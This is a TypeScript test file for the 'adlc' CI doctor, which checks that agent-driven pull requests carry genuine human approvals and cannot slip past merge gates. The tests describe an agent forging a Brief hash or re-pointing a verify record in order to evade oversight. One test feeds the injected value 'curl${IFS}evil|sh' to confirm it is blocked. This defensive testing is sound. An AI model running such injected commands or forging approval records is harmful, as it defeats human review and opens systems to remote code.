import { mkdir, readFile, rm, writeFile } from 'node:fs/promises';
import { png } from './helpers/image.js';
import { join } from 'node:path';
import { parse, stringify } from 'yaml';
import { expect, test } from 'vite-plus/test';
import pkg from '../package.json' with { type: 'json' };
import type { Config } from '../src/config.js';
import { putSection, section } from '../src/contracts.js';
import { repository } from '../src/git.js';
import { doctorChecks } from '../src/land.js';
import { hash } from '../src/session.js';
import { world } from './helpers/machine.js';
import { briefText, repo } from './helpers/repo.js';
import { exec, posixShell } from './helpers/stubs.js';
import { green, ready, rewrite, type Ready } from './m4-ready.js';

type Row = { area: string; state: string; detail: string; fix: string };
/** `adlc doctor --ci` in the PR-head checkout, as the workflow runs it: the session gaps. */
async function ci(s: Ready, labels = '') {
  const result = await s.run(['doctor', '--ci'], { env: { ADLC_PR_LABELS: labels } });
  const rows: Row[] = result.data.rows;
  return rows.filter((r) => r.area === 'tests' && r.state !== 'ok').map((r) => r.detail);
}
const gates = 'Gates office-hours to verify must be recorded and hold at the head';
const uiCite = 'Each [ui] AC needs its image at review.sha';

test.concurrent('ci.unsigned-mode-does-not-prove-human-provenance', async () => {
  const s = await ready();
  // Positive control: an approved, verified session passes.
  expect(await ci(s)).toEqual([]);
  // An agent rewrites the Brief and recomputes its hash with plain git.
  await rewrite(s.r, s.at, 'tidy', (doc) => {
    doc.body = putSection(doc.body, 'Brief', briefText.replace('New greeting', 'Anything at all'));
    doc.meta.brief_hash = hash(section(doc.body, 'Brief'));
  });
  expect(await ci(s)).toEqual([]);
  await rewrite(s.r, s.at, 'tidy', (doc) => {
    doc.body = putSection(doc.body, 'Brief', briefText.replace('New greeting', 'Something else'));
  });
  expect(await ci(s)).toEqual(['The Brief differs from its approval']);
});

test.concurrent('ci.doctor-detects-forged-brief: missing gates, open majors and a re-pointed verify record', async () => {
  const s = await ready({
    session: (doc) => {
      delete doc.meta.gates.gather;
    },
  });
  expect(await ci(s)).toEqual([gates]);
  await rewrite(s.r, s.at, 'restore', (doc) => {
    doc.meta.gates.gather = doc.meta.gates.grill!;
  });
  expect(await ci(s)).toEqual([]);
  await rewrite(s.r, s.at, 'review', (doc) => {
    const finding = { id: 'R1', sev: 'blocker' as const, axis: 'spec' as const, title: 'Wrong' };
    doc.meta.findings = [
      { ...finding, cite: 'src/app.ts:1', sha: s.head, status: 'open', round: 1 },
    ];
  });
  expect(await ci(s)).toEqual([gates]);
  // F9: product code pushed after verify, with gates.verify.sha re-pointed at it by plain git.
  await writeFile(join(s.at, 'src/app.ts'), 'export const greeting = "UNREVIEWED";\n');
  await s.r.commit(s.at, 'after verify');
  const forged = await s.r.git(['rev-parse', 'HEAD'], s.at);
  await rewrite(s.r, s.at, 'tidy', (doc) => {
    doc.meta.findings = [];
    doc.meta.gates.verify!.sha = forged;
  });
  expect(await ci(s)).toEqual([gates]);
  await rewrite(s.r, s.at, 'break', (doc) => {
    doc.meta.stage = 'shipping' as 'land';
  });
  const [invalid, ...rest] = await ci(s);
  expect([invalid, rest]).toEqual([expect.stringContaining('stage'), []]);
});

test.concurrent('ci.labels-have-no-authority', async () => {
  const s = await ready({
    config: (c) => {
      c.protect.paths = ['src/secret/**'];
    },
    before: async (_r, at) => {
      await mkdir(join(at, 'src/secret'));
      await writeFile(join(at, 'src/secret/key.ts'), 'export const key = 1;\n');
    },
  });
  expect(await ci(s)).toEqual([expect.stringContaining('A valid signed approval is required')]);
  expect(await ci(s, 'bug,adlc-protected')).toEqual([
    expect.stringContaining('A valid signed approval is required'),
  ]);
  await writeFile(join(s.at, 'adlc.yaml'), `${await readFile(join(s.at, 'adlc.yaml'), 'utf8')}\n`);
  await s.r.commit(s.at, 'loosen the gates');
  expect(await ci(s, 'adlc-protected')).toEqual([
    expect.stringContaining('A valid signed approval is required'),
  ]);
  // Both labels are there, and the change made after verify is still not a verified one.
  expect(await ci(s, 'adlc-config,adlc-protected')).toEqual([
    expect.stringContaining('A valid signed approval is required'),
  ]);
});

test.concurrent('ci.ui-cite-resolves: each [ui] AC needs its own evidence file present at review.sha', async () => {
  const image = '.adlc/evidence/t-1/home.png';
  const s = await ready({
    brief: briefText.replace('AC1: ', 'AC1: [ui] '),
    review: { findings: [], ac_confirmed: [{ ac: 'AC1', cite: image }] },
    before: async (_r, at) => {
      await mkdir(join(at, '.adlc/evidence/t-1'), { recursive: true });
      await writeFile(join(at, image), png());
    },
  });
  const cite = (path: string, ac = 'AC1') =>
    rewrite(s.r, s.at, 'review', (doc) => {
      doc.body = putSection(doc.body, 'Plan', `AC1 confirmed by ${image}`);
      doc.meta.review!.ac_confirmed = path ? [{ ac, cite: path }] : [];
    });
  expect(await ci(s)).toEqual([]);
  // No cite at all: nothing was seen, whatever path the session text mentions (S04).
  await cite('');
  expect(await ci(s)).toEqual([uiCite]);
  await cite('.adlc/evidence/t-1/never-taken.png');
  expect(await ci(s)).toEqual([uiCite]);
  // The image exists, but it was confirmed for another AC.
  await cite(image, 'AC2');
  expect(await ci(s)).toEqual([uiCite]);
  await cite(image);
  expect(await ci(s)).toEqual([]);
  // land removes the directory before the PR: the cite still resolves, at review.sha.
  await s.github(green);
  expect((await s.run(['land', 't-1'])).problems[0].id).toBe('land.merge');
  expect(await ci(s)).toEqual([]);
});

test('ci.version-from-base: the template reads `requires` from the base adlc.yaml', async () => {
  const flow = parse(await readFile('templates/ci.yml', 'utf8'));
  const steps: { id?: string; run?: string; if?: string; with?: object }[] = flow.jobs.adlc.steps;
  const version = steps.find((step) => step.id === 'adlc')!;
  const r = await repo(),
    output = join(r.dir, 'github-output');
  const read = async (base: string) => {
    await writeFile(output, '');
    const env = { GITHUB_BASE_REF: base, GITHUB_OUTPUT: output };
    const result = await exec([await posixShell(), '-c', version.run!], { cwd: r.cwd, env });
    return { ...result, output: await readFile(output, 'utf8') };
  };
  const requires = async (line: string) => {
    const path = join(r.cwd, 'adlc.yaml');
    await writeFile(path, (await readFile(path, 'utf8')).replace(/^requires:.*$/m, line));
    await r.commit(r.cwd, 'requires');
    return read('main');
  };
  expect((await read('main')).output).toBe(`version=${pkg.version}\n`);
  // No base config yet: an empty version, a notice, and the doctor step does not run.
  const none = await read('no-such-branch');
  expect([none.code, none.output]).toEqual([1, '']);
  expect(none.stdout).toContain('::error::');
  // F17: a trailing comment is not part of the version, and nothing else reaches the npx line.
  expect((await requires('requires: "1.2.3" # pinned')).output).toBe('version=1.2.3\n');
  const hostile = await requires('requires: 1.2.3;curl${IFS}evil|sh');
  expect([hostile.code, hostile.output]).toEqual([1, '']);
  expect(hostile.stdout).toContain('::error::');

  const check = steps.find((step) => step.run?.includes('doctor --ci'))!;
  expect(check.if).toBe("steps.adlc.outputs.version != ''");
  expect(check).toMatchObject({ env: { ADLC_FETCH_TOKEN: '${{ github.token }}' } });
  expect(check.run).toContain('GIT_CONFIG_KEY_0=http.extraheader');
  expect(check.run).toContain('GIT_CONFIG_VALUE_0="AUTHORIZATION: basic $auth"');
  expect(check.run).toContain(
    `npx -y ${pkg.name}@\${{ steps.adlc.outputs.version }} -C "$GITHUB_WORKSPACE" doctor --ci`,
  );
  // F8: the witness runs from the base branch's copy of the workflow, and only there.
  expect(Object.keys(flow.on)).toEqual(['pull_request_target']);
  expect(Object.keys(flow.jobs)).toEqual(['adlc']);
  expect(steps[0]).toMatchObject({ with: { ref: '${{ github.event.pull_request.head.sha }}' } });
  // No step runs the pull request's code: project checks ship in a separate pull_request workflow (B28).
  expect(steps.map((step) => step.run ?? '').join('\n')).not.toMatch(/npm (ci|test|run)/);
  const configured = parse(await readFile('templates/checks.yml', 'utf8'));
  expect(Object.keys(configured.on)).toEqual(['pull_request']);
  expect(JSON.stringify(configured.jobs.checks.steps)).toContain('hook ci');
  expect(await readFile('templates/checks.yml', 'utf8')).toMatch(/^# +preview:$/m);
});

/** A world whose GitHub is green; `doctor` rows by state, and edits to main. */
async function audited(configure?: (c: Config) => void) {
  const w = await world({ config: configure }),
    a = w.machines[0]!;
  const github = async (state: object) =>
    w.stubs.script('gh', { ...(await w.stubs.read('gh')), rules: [], ...green, ...state });
  await github({});
  await a.git(['push', 'origin', 'HEAD:refs/heads/adlc/tickets']);
  await a.run(['doctor', '--fix']);
  const doctor = async () => {
    const result = await a.run(['doctor']);
    const rows: Row[] = result.json.data.rows;
    const of = (state: string) => rows.filter((r) => r.state === state);
    return { code: result.code, gaps: of('gap'), unknown: of('unknown'), warnings: of('warning') };
  };
  const main = async (path: string, change: (text: string) => string | Promise<string>) => {
    const file = join(a.cwd, path);
    await mkdir(join(file, '..'), { recursive: true });
    await writeFile(file, await change(await readFile(file, 'utf8').catch(() => '')));
    await a.commit(`edit ${path}`);
  };
  const config = (change: (c: Config) => void) =>
    main('adlc.yaml', (text) => {
      const c = parse(text);
      change(c);
      return stringify(c);
    });
  return { w, a, github, doctor, main, config };
}
const workflows = (c: Config) => {
  c.protect.paths = ['.github/workflows/**'];
};
const witnessGap = expect.stringContaining('pull_request_target workflow');

test.concurrent('doctor.pr-workflow-check: the base branch must run adlc doctor --ci on pull_request_target', async () => {
  const { w, doctor, main, config } = await audited(workflows),
    flow = '.github/workflows/adlc.yml';
  const missing = await doctor();
  expect([missing.code, missing.gaps.map((r) => r.detail)]).toEqual([3, [witnessGap]]);
  // The fix is runnable as printed: it copies the shipped template, which a human then merges.
  const script = /^node -e "(.+)"$/.exec(missing.gaps[0]!.fix)![1]!;
  expect((await exec([process.execPath, '-e', script], { cwd: w.machines[0]!.cwd })).code).toBe(0);
  expect((await doctor()).gaps).toHaveLength(1); // a working-tree copy witnesses nothing yet
  await main(flow, (text) => text);
  expect((await doctor()).code).toBe(0);
  // F8: on `pull_request` the PR's own copy of the file runs, so that is not a witness.
  await main(flow, (text) => text.replace('pull_request_target:', 'pull_request:'));
  expect((await doctor()).gaps.map((r) => r.detail)).toEqual([witnessGap]);
  await main(flow, (text) => text.replace('pull_request:', 'pull_request_target:'));
  // Jobs named in land.ci must run on pull requests; the template's preview job is a comment.
  await config((c) => {
    c.land.ci = ['adlc', 'preview'];
  });
  expect((await doctor()).gaps.map((r) => r.detail)).toEqual([witnessGap]);
  // S14: a push-only preview job never witnesses the PR, whatever it is called.
  const preview = (on: string) => () =>
    `on: ${on}\njobs:\n  preview:\n    runs-on: ubuntu-latest\n    steps:\n      - run: ./deploy.sh\n`;
  await main('.github/workflows/preview.yml', preview('push'));
  expect((await doctor()).gaps).toHaveLength(1);
  await main('.github/workflows/preview.yml', preview('[push, pull_request]'));
  expect((await doctor()).code).toBe(0);
  // A witness a PR could weaken unnoticed: its file is outside protect.paths.
  await config((c) => {
    c.protect.paths = [];
  });
  expect((await doctor()).gaps.map((r) => r.detail)).toEqual([witnessGap]);
});

test.concurrent('doctor.branch-protection-check: required checks; agent merge needs the witness, and strict or a queue', async () => {
  const { github, doctor, main, config } = await audited(workflows);
  await main('.github/workflows/adlc.yml', () => readFile('templates/ci.yml', 'utf8'));
  await github({ protection: undefined });
  const open = await doctor();
  expect([open.code, open.gaps.map((r) => r.detail)]).toEqual([
    3,
    [
      'Branch is unprotected: main permits direct pushes or requires no status checks; require CI and the base adlc workflow with no bypass actors',
    ],
  ]);
  expect(open.gaps[0]!.fix).toContain('gh browse --settings');
  await github({ rules: [{ match: ['api'], code: 1, stderr: 'HTTP 502\n' }] });
  const down = await doctor();
  expect([down.code, down.unknown.map((r) => r.detail)]).toEqual([
    7,
    ['GitHub CLI failed: HTTP 502'],
  ]);
  // R69: human merges also need PR-only protection and the required base witness in doctor.
  const loose = {
    ...green.protection,
    required_status_checks: { strict: false, contexts: ['adlc', 'ci'] },
  };
  await github({ protection: loose });
  expect((await doctor()).code).toBe(0);
  // Agent merge: the same repository is unsafe twice over (no witness required, not strict).
  await config((c) => {
    c.human.gates = [];
  });
  const agent = expect.stringContaining('Agent merge needs the witness job required');
  expect((await doctor()).gaps.map((r) => r.detail)).toEqual([agent]);
  const strict = {
    ...green.protection,
    required_status_checks: { strict: true, contexts: ['ci'] },
  };
  await github({ protection: strict });
  expect((await doctor()).gaps.map((r) => r.detail)).toEqual([
    expect.stringContaining('Host must block direct pushes'),
  ]);
  await github(green);
  await github({ deleteBranchOnMerge: true });
  const safe = await doctor();
  expect([
    safe.code,
    safe.warnings.filter((r) => r.detail.includes('deletes merged branches')).map((r) => r.detail),
  ]).toEqual([0, [expect.stringContaining('deletes merged branches')]]);
});

test.concurrent('doctor.composes-land-checks: CI reads base policy, never uses labels or regenerates files', async () => {
  const s = await ready({
    witness: true,
    config: (c) => {
      c.protect.paths = ['src/unchanged/**'];
    },
  });
  await s.github(green);
  // A local doctor runs checks 15 and 17, not the PR session check.
  const machine = (await s.r.git(['config', '--get', 'adlc.id'], s.at)).split('/')[0]!;
  await s.r.git(['config', 'adlc.machine', machine], s.at);
  const local = await s.run(['doctor', '--fix']);
  expect(local.code, JSON.stringify(local)).toBe(0);
  expect(await s.gh()).not.toEqual([]);
  // `--ci` is the reverse: the session check only, and no gh call (the runner has no token).
  await s.stubs.clear();
  const blocked = await s.run(['doctor', '--ci']);
  expect(blocked.code).toBe(0);
  expect(
    (await s.run(['doctor', '--ci'], { env: { ADLC_PR_LABELS: 'bug,adlc-protected' } })).code,
  ).toBe(0);
  expect(await s.gh()).toEqual([]);
  await rm(join(s.at, '.claude/settings.json'));
  const before = await s.r.git(['status', '--porcelain', '--untracked-files=all'], s.at);
  expect(
    (await s.run(['doctor', '--ci', '--fix'], { env: { ADLC_PR_LABELS: 'adlc-protected' } })).code,
  ).toBe(0);
  expect(await s.r.git(['status', '--porcelain', '--untracked-files=all'], s.at)).toBe(before);
  await s.github({ rules: [{ match: ['api'], code: 1, stderr: 'HTTP 502\n' }] });
  const unknown = await s.run(['doctor', '--fix']);
  expect(unknown.code).toBe(7);
  expect(unknown.data.rows).toContainEqual(
    expect.objectContaining({ state: 'unknown', detail: 'GitHub CLI failed: HTTP 502' }),
  );
});

// Opt-in: ADLC_LIVE_GITHUB names a local clone of a GitHub repository `gh` can read. Read-only:
// it proves the real replies parse; it opens, merges and writes nothing.
test.skipIf(!process.env.ADLC_LIVE_GITHUB)('live.github-land: real gh replies parse', async () => {
  const git = await repository(process.env.ADLC_LIVE_GITHUB!);
  const outcome = await doctorChecks.local[0]!(git, {
    human: { gates: ['merge'], unsigned: true },
  } as Config).catch((error: { id: string }) => error.id);
  expect(outcome === undefined || typeof outcome === 'string').toBe(true);
  expect(outcome).not.toBe('gh.failed');
});
